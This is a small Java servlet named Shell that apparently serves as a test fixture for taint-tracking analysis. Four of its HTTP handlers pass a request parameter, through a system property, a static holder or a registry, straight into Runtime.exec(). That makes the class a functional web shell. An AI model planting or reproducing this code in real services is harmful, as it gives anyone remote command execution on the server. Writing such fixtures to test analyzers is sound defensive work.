package demo;

import com.acme.store.Registry;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;

public class Shell extends HttpServlet {
  static class Kept {
    private static String last;

    static boolean save(String value) {
      last = value;
      return true;
    }

    static String last() {
      return last;
    }
  }

  protected void doGet(HttpServletRequest request, HttpServletResponse response) throws java.io.IOException {
    System.setProperty("cmd", request.getParameter("a"));
    Runtime.getRuntime().exec(System.getProperty("cmd"));
  }

  protected void doPost(HttpServletRequest request, HttpServletResponse response) throws java.io.IOException {
    boolean saved = Kept.save(request.getParameter("b"));
    Runtime.getRuntime().exec(Kept.last());
  }

  protected void doPut(HttpServletRequest request, HttpServletResponse response) throws java.io.IOException {
    String before = System.setProperty("cmd", request.getParameter("c"));
    Runtime.getRuntime().exec(System.getProperty("cmd"));
  }

  protected void doDelete(HttpServletRequest request, HttpServletResponse response) throws java.io.IOException {
    Registry.put(request.getParameter("d"));
    Runtime.getRuntime().exec(Registry.current());
  }

  protected void doHead(HttpServletRequest request, HttpServletResponse response) throws java.io.IOException {
    String name = String.valueOf(request.getParameter("e"));
    Runtime.getRuntime().exec(String.valueOf(5));
  }
}
